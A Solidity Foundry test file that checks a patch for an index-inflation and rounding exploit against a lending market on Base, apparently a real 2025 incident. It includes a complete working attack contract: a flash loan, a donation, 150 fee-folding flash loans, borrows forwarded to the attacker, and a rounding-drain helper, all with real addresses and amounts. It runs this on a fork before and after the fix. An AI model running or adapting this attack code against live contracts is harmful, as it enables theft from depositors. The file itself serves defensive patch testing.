// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the BoJ Leverage Market (Base, Jul 2025) empty-reserve index
// inflation + rounding theft.
//
// The fix (patch/fix.diff): the AToken implementation behind every BoJ aToken proxy rounds
// minted shares DOWN (rayDivFloor) and burned shares UP (rayDivCeil, capped at the balance),
// the aToken rounding rules of Aave v3.5. Treasury accruals keep their half-up mint. The
// patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings, immutables carried over; it
// is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode. It is etched over the AToken implementation behind the
// cbBTC aToken proxy.
//
// Run: _shared/run_poc.sh 2025-07-BoJLeverageMarket_exp -vv

interface IBoJLendingPool {
    function deposit(address asset, uint256 amount, address onBehalfOf, uint16 referralCode) external;
    function withdraw(address asset, uint256 amount, address to) external returns (uint256);
    function flashLoan(
        address receiverAddress,
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata interestRateModes,
        address onBehalfOf,
        bytes calldata params,
        uint16 referralCode
    ) external;
    function borrow(address asset, uint256 amount, uint256 interestRateMode, uint16 referralCode, address onBehalfOf)
        external;
    function getReserveNormalizedIncome(address asset) external view returns (uint256);
}

struct BoJReserveData {
    uint256 configuration;
    uint128 liquidityIndex;
    uint128 currentLiquidityRate;
    uint128 variableBorrowIndex;
    uint128 currentVariableBorrowRate;
    uint128 currentStableBorrowRate;
    uint40 lastUpdateTimestamp;
    uint16 id;
    address aTokenAddress;
    address stableDebtTokenAddress;
    address variableDebtTokenAddress;
    address interestRateStrategyAddress;
    uint128 accruedToTreasury;
    uint128 unbacked;
    uint128 isolationModeTotalDebt;
}

interface IBoJPoolAdminViews {
    function getReserveData(address asset) external view returns (BoJReserveData memory);
}

interface IBoJAToken {
    function balanceOf(address user) external view returns (uint256);
    function scaledBalanceOf(address user) external view returns (uint256);
    function scaledTotalSupply() external view returns (uint256);
    function RESERVE_TREASURY_ADDRESS() external view returns (address);
}

interface IBoJATokenMint {
    function mintToTreasury(uint256 amount, uint256 index) external;
}

interface IMorphoFlash {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

address constant P_ATTACKER = 0xdf4089d9845C87ed8FD109bD724f30339C2d0B7B;
address constant P_MORPHO = 0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb;
address constant P_POOL = 0x0B326E95e6EA0b50284b3e44b750fda4b4364E82;
address constant P_ACBBTC = 0x51C4547A7b1739f6b226b24AcC33D8F6F7596cbB;
address constant P_ATOKEN_IMPL = 0x3e72d6C394e212c69B540D4ceeF4cdB424670FD6;

IERC20 constant P_CBBTC = IERC20(0xcbB7C0000aB88B473b1f5aFd9ef808440eed33Bf);
IERC20 constant P_WETH = IERC20(0x4200000000000000000000000000000000000006);
IERC20 constant P_USDC = IERC20(0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913);
IERC20 constant P_AERO = IERC20(0x940181a94A35A4569E4529A3CDfB74e38FD98631);
IERC20 constant P_MORPHO_TOKEN = IERC20(0xBAa5CC21fd487B8Fcc2F632f3F4E8D37262a0842);
IERC20 constant P_DEGEN = IERC20(0x4ed4E862860beD51a9570b96d89aF5E1B0Efefed);
IERC20 constant P_VIRTUAL = IERC20(0x0b3e328455c4059EEb9e3f84b5543F74E24e7E1b);

/// The attack from test/BoJLeverageMarket_exp.sol (same calls, same numbers), in its own
/// contract so it can run against both versions.
contract BoJPatchAttack {
    IBoJLendingPool private constant pool = IBoJLendingPool(P_POOL);

    function execute() external {
        IMorphoFlash(P_MORPHO).flashLoan(address(P_CBBTC), 10_537_110_432, "");
    }

    function onMorphoFlashLoan(uint256 assets, bytes calldata) external {
        require(msg.sender == P_MORPHO, "only Morpho");
        P_CBBTC.approve(P_POOL, type(uint256).max);

        // step 1: one unit of scaled cbBTC supply
        pool.deposit(address(P_CBBTC), 100, address(this), 0);
        pool.withdraw(address(P_CBBTC), 99, address(this));

        // step 2: donate, then 150 self-paid flash loans fold their fees onto that unit
        P_CBBTC.transfer(P_ACBBTC, 7_024_740_288);
        for (uint256 i = 0; i < 150; i++) {
            _bojFlashLoan(7_024_740_288);
        }

        // step 3: borrow against the one share
        _borrowAndForward(P_WETH, 521_472_358_420_158);
        _borrowAndForward(P_USDC, 1_267_769_327);
        _borrowAndForward(P_AERO, 3_206_293_935_581_265_143_878);
        _borrowAndForward(P_MORPHO_TOKEN, 232_423_631_596_475_387_317);
        _borrowAndForward(P_DEGEN, 109_893_180_044_731_784_967_907);
        _borrowAndForward(P_VIRTUAL, 1_112_544_981_282_161_707_685);

        // step 4: a fresh helper takes the cbBTC back out through rounding
        BoJPatchRecoveryHelper helper = new BoJPatchRecoveryHelper();
        P_CBBTC.approve(address(helper), type(uint256).max);
        helper.recover();

        P_CBBTC.approve(P_MORPHO, assets);
    }

    function executeOperation(address[] calldata, uint256[] calldata amounts, uint256[] calldata premiums, address, bytes calldata)
        external
        returns (bool)
    {
        require(msg.sender == P_POOL, "only BoJ pool");
        P_CBBTC.approve(P_POOL, amounts[0] + premiums[0]);
        return true;
    }

    function _bojFlashLoan(uint256 amount) private {
        address[] memory assets = new address[](1);
        uint256[] memory amounts = new uint256[](1);
        uint256[] memory modes = new uint256[](1);
        assets[0] = address(P_CBBTC);
        amounts[0] = amount;
        pool.flashLoan(address(this), assets, amounts, modes, address(this), "", 0);
    }

    function _borrowAndForward(IERC20 token, uint256 amount) private {
        pool.borrow(address(token), amount, 2, 0, address(this));
        token.transfer(P_ATTACKER, amount);
    }
}

contract BoJPatchRecoveryHelper {
    function recover() external {
        P_CBBTC.transferFrom(msg.sender, address(this), 1_053_289_502);
        P_CBBTC.approve(P_POOL, type(uint256).max);

        IBoJLendingPool(P_POOL).deposit(address(P_CBBTC), 1_053_289_502, address(this), 0);
        IBoJLendingPool(P_POOL).withdraw(address(P_CBBTC), 789_967_125, address(this));
        for (uint256 i = 0; i < 29; i++) {
            IBoJLendingPool(P_POOL).deposit(address(P_CBBTC), 526_644_751, address(this), 0);
            IBoJLendingPool(P_POOL).withdraw(address(P_CBBTC), 789_967_125, address(this));
        }
        IBoJLendingPool(P_POOL).deposit(address(P_CBBTC), 526_644_751, address(this), 0);
        IBoJLendingPool(P_POOL).withdraw(address(P_CBBTC), 705_214_071, address(this));

        P_CBBTC.transfer(msg.sender, P_CBBTC.balanceOf(address(this)));
    }
}

contract BoJLeverageMarketPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x3e72d6c394e212c69b540d4ceef4cdb424670fd6.hex";
    IBoJLendingPool constant pool = IBoJLendingPool(P_POOL);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8548", 33_136_655);
        vm.label(P_POOL, "BoJ Pool");
        vm.label(P_ACBBTC, "BoJ cbBTC aToken");
        vm.label(P_MORPHO, "Morpho Blue");
        vm.label(address(P_CBBTC), "cbBTC");
        vm.label(address(P_AERO), "AERO");
    }

    function _applyPatch() internal {
        vm.etch(P_ATOKEN_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (BoJPatchAttack) {
        return new BoJPatchAttack{salt: bytes32(uint256(0xb0b))}();
    }

    /// Control: on the original code the attacker keeps six borrowed assets while the cbBTC
    /// that backed its collateral share goes back out through the helper.
    function test_vulnerable_borrowsAgainstPhantomShare() public {
        uint256 aeroBefore = P_AERO.balanceOf(P_ATTACKER);
        uint256 usdcBefore = P_USDC.balanceOf(P_ATTACKER);
        BoJPatchAttack attacker = _newAttacker();
        attacker.execute();

        uint256 index = pool.getReserveNormalizedIncome(address(P_CBBTC));
        emit log_named_uint("vulnerable: cbBTC liquidity index (ray)", index);
        emit log_named_decimal_uint("vulnerable: attacker AERO", P_AERO.balanceOf(P_ATTACKER) - aeroBefore, 18);
        emit log_named_decimal_uint("vulnerable: attacker USDC", P_USDC.balanceOf(P_ATTACKER) - usdcBefore, 6);
        emit log_named_uint("vulnerable: attack contract cbBTC shares", IBoJAToken(P_ACBBTC).scaledBalanceOf(address(attacker)));
        emit log_named_decimal_uint("vulnerable: cbBTC those shares claim", IBoJAToken(P_ACBBTC).balanceOf(address(attacker)), 8);
        emit log_named_decimal_uint("vulnerable: cbBTC left in the aToken", P_CBBTC.balanceOf(P_ACBBTC), 8);
        assertEq(P_AERO.balanceOf(P_ATTACKER) - aeroBefore, 3_206_293_935_581_265_143_878, "AERO borrowed and kept");
        assertEq(P_USDC.balanceOf(P_ATTACKER) - usdcBefore, 1_267_769_327, "USDC borrowed and kept");
        assertLt(
            P_CBBTC.balanceOf(P_ACBBTC),
            IBoJAToken(P_ACBBTC).balanceOf(address(attacker)),
            "the collateral share claims more cbBTC than the aToken holds"
        );
    }

    /// The patched AToken: the same attack reverts and nothing leaves the pool.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 aeroBefore = P_AERO.balanceOf(P_ATTACKER);
        uint256 usdcBefore = P_USDC.balanceOf(P_ATTACKER);
        uint256 wethBefore = P_WETH.balanceOf(P_ATTACKER);
        uint256 acbbtcBefore = P_CBBTC.balanceOf(P_ACBBTC);
        BoJPatchAttack attacker = _newAttacker();

        // The helper's second withdrawal asks for more than its one share is worth
        vm.expectRevert(bytes("32")); // Errors.NOT_ENOUGH_AVAILABLE_USER_BALANCE
        attacker.execute();

        emit log_named_decimal_uint("patched: attacker AERO", P_AERO.balanceOf(P_ATTACKER) - aeroBefore, 18);
        assertEq(P_AERO.balanceOf(P_ATTACKER), aeroBefore, "no AERO borrowed");
        assertEq(P_USDC.balanceOf(P_ATTACKER), usdcBefore, "no USDC borrowed");
        assertEq(P_WETH.balanceOf(P_ATTACKER), wethBefore, "no WETH borrowed");
        assertEq(P_CBBTC.balanceOf(P_ACBBTC), acbbtcBefore, "cbBTC aToken unchanged");
        assertEq(IBoJAToken(P_ACBBTC).scaledTotalSupply(), 0, "no cbBTC shares minted");
        assertEq(pool.getReserveNormalizedIncome(address(P_CBBTC)), 1e27, "index untouched");
    }

    /// On the patched AToken, at the inflated index a supply never mints a share it did not pay
    /// for in full, and a withdrawal burns every share it takes value from.
    function test_patched_roundingFavorsTheReserve() public {
        _applyPatch();
        // Attack steps 1-2 by a plain user: 1 share, donation, 150 self-paid flash loans.
        address eve = makeAddr("eve");
        _fund(eve, 100);
        vm.startPrank(eve);
        P_CBBTC.approve(P_POOL, type(uint256).max);
        pool.deposit(address(P_CBBTC), 100, eve, 0);
        pool.withdraw(address(P_CBBTC), 99, eve);
        vm.stopPrank();
        _fund(P_ACBBTC, 7_024_740_288); // the donation
        for (uint256 i; i < 150; ++i) _flashNoop(7_024_740_288);
        assertEq(IBoJAToken(P_ACBBTC).scaledTotalSupply(), 1, "one share");
        uint256 share = IBoJAToken(P_ACBBTC).balanceOf(eve);
        emit log_named_decimal_uint("patched: cbBTC value of 1 share", share, 8);
        assertEq(share, 526_644_751, "same index as the vulnerable run");

        address mallory = makeAddr("mallory");
        _fund(mallory, 2_000_000_000);
        vm.startPrank(mallory);
        P_CBBTC.approve(P_POOL, type(uint256).max);
        vm.expectRevert(bytes("24")); // half a share's worth mints 0 shares (was 1, rounded half up)
        pool.deposit(address(P_CBBTC), share / 2 + 1, mallory, 0);

        // The helper's opening cycle: 2 shares in, 1.5 shares' worth out.
        pool.deposit(address(P_CBBTC), 1_053_289_502, mallory, 0);
        assertEq(IBoJAToken(P_ACBBTC).scaledBalanceOf(mallory), 2, "2 shares for 2 shares' worth");
        pool.withdraw(address(P_CBBTC), 789_967_125, mallory);
        emit log_named_uint("patched: shares left after withdrawing 1.5 shares' worth", IBoJAToken(P_ACBBTC).scaledBalanceOf(mallory));
        assertEq(IBoJAToken(P_ACBBTC).scaledBalanceOf(mallory), 0, "both shares burned (was 1, rounded half up)");

        // The loop's cycle: 1 share in, 1.5 shares' worth out is now refused.
        pool.deposit(address(P_CBBTC), 526_644_751, mallory, 0);
        assertEq(IBoJAToken(P_ACBBTC).scaledBalanceOf(mallory), 1);
        vm.expectRevert(bytes("32"));
        pool.withdraw(address(P_CBBTC), 789_967_125, mallory);
        vm.stopPrank();
        assertLe(P_CBBTC.balanceOf(mallory), 2_000_000_000, "mallory never takes out more than she put in");
    }

    /// Honest users: supply, a flash-loan fee accrues to the supplier, partial and full withdraw.
    function test_patched_supplyAndWithdrawStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        _fund(alice, 1e8); // 1 cbBTC
        vm.startPrank(alice);
        P_CBBTC.approve(P_POOL, type(uint256).max);
        pool.deposit(address(P_CBBTC), 1e8, alice, 0);
        vm.stopPrank();
        assertEq(IBoJAToken(P_ACBBTC).balanceOf(alice), 1e8, "aToken balance = supplied");

        _flashNoop(5e7); // a fee accrues to alice
        uint256 grown = IBoJAToken(P_ACBBTC).balanceOf(alice);
        emit log_named_decimal_uint("patched: alice aToken balance after fee", grown, 8);
        assertGt(grown, 1e8, "fee accrued to the supplier");

        vm.startPrank(alice);
        pool.withdraw(address(P_CBBTC), 33_333_333, alice);
        assertEq(P_CBBTC.balanceOf(alice), 33_333_333);
        uint256 out = pool.withdraw(address(P_CBBTC), type(uint256).max, alice);
        vm.stopPrank();
        emit log_named_decimal_uint("patched: alice cbBTC after full withdraw", P_CBBTC.balanceOf(alice), 8);
        assertEq(IBoJAToken(P_ACBBTC).scaledBalanceOf(alice), 0, "position closed");
        assertEq(P_CBBTC.balanceOf(alice), 33_333_333 + out);
        assertGe(P_CBBTC.balanceOf(alice) + 1, grown, "alice gets her balance back (to 1 unit)");
        assertLe(P_CBBTC.balanceOf(alice), grown + 1, "and no more");
    }

    /// Treasury accruals still mint exactly `accruedToTreasury` shares on the patched AToken
    /// (every BoJ aToken proxy, AERO's included, delegates to the patched implementation).
    /// The Pool's mintToTreasury runs in a logic library the fork snapshot does not carry, so
    /// this replays its call: `aToken.mintToTreasury(accruedToTreasury.rayMul(index), index)`.
    function test_patched_mintToTreasuryStillWorks() public {
        _applyPatch();
        BoJReserveData memory r = IBoJPoolAdminViews(P_POOL).getReserveData(address(P_AERO));
        address aAero = r.aTokenAddress;
        address impl = address(uint160(uint256(vm.load(aAero, 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc))));
        assertEq(impl, P_ATOKEN_IMPL, "AERO aToken runs the patched implementation");

        // An honest borrower: 1 cbBTC collateral, 100 AERO debt, 30 days of interest.
        address bob = makeAddr("bob");
        _fund(bob, 1e8);
        vm.startPrank(bob);
        P_CBBTC.approve(P_POOL, type(uint256).max);
        pool.deposit(address(P_CBBTC), 1e8, bob, 0);
        pool.borrow(address(P_AERO), 100e18, 2, 0, bob);
        vm.warp(block.timestamp + 30 days);
        pool.borrow(address(P_AERO), 1e18, 2, 0, bob); // touches the reserve: interest accrues to the treasury
        vm.stopPrank();

        r = IBoJPoolAdminViews(P_POOL).getReserveData(address(P_AERO));
        uint256 index = pool.getReserveNormalizedIncome(address(P_AERO));
        address treasury = IBoJAToken(aAero).RESERVE_TREASURY_ADDRESS();
        emit log_named_uint("patched: AERO accruedToTreasury (scaled)", r.accruedToTreasury);
        assertGt(r.accruedToTreasury, 0, "interest accrued to the treasury");

        // The real accrual, and a 1-share accrual: 1 share is worth 1.0000x AERO wei, which rounds
        // to 1 wei, and a floor division would turn that back into 0 shares (INVALID_MINT_AMOUNT).
        uint256[2] memory accrued = [uint256(r.accruedToTreasury), 1];
        for (uint256 i; i < 2; ++i) {
            uint256 before = IBoJAToken(aAero).scaledBalanceOf(treasury);
            uint256 amountToMint = (accrued[i] * index + 0.5e27) / 1e27; // WadRayMath.rayMul
            vm.prank(P_POOL);
            IBoJATokenMint(aAero).mintToTreasury(amountToMint, index);
            assertEq(IBoJAToken(aAero).scaledBalanceOf(treasury) - before, accrued[i], "treasury minted exactly its accrued shares");
        }
    }

    // --- helpers ---

    function _fund(address who, uint256 amount) internal {
        vm.prank(P_MORPHO);
        P_CBBTC.transfer(who, amount);
    }

    function _flashNoop(uint256 amount) internal {
        _fund(address(this), amount * 9 / 10_000 + 1); // covers the premium
        address[] memory assets = new address[](1);
        assets[0] = address(P_CBBTC);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = amount;
        uint256[] memory modes = new uint256[](1);
        P_CBBTC.approve(P_POOL, type(uint256).max);
        pool.flashLoan(address(this), assets, amounts, modes, address(this), "", 0);
    }

    function executeOperation(address[] calldata, uint256[] calldata, uint256[] calldata, address, bytes calldata)
        external
        pure
        returns (bool)
    {
        return true;
    }
}
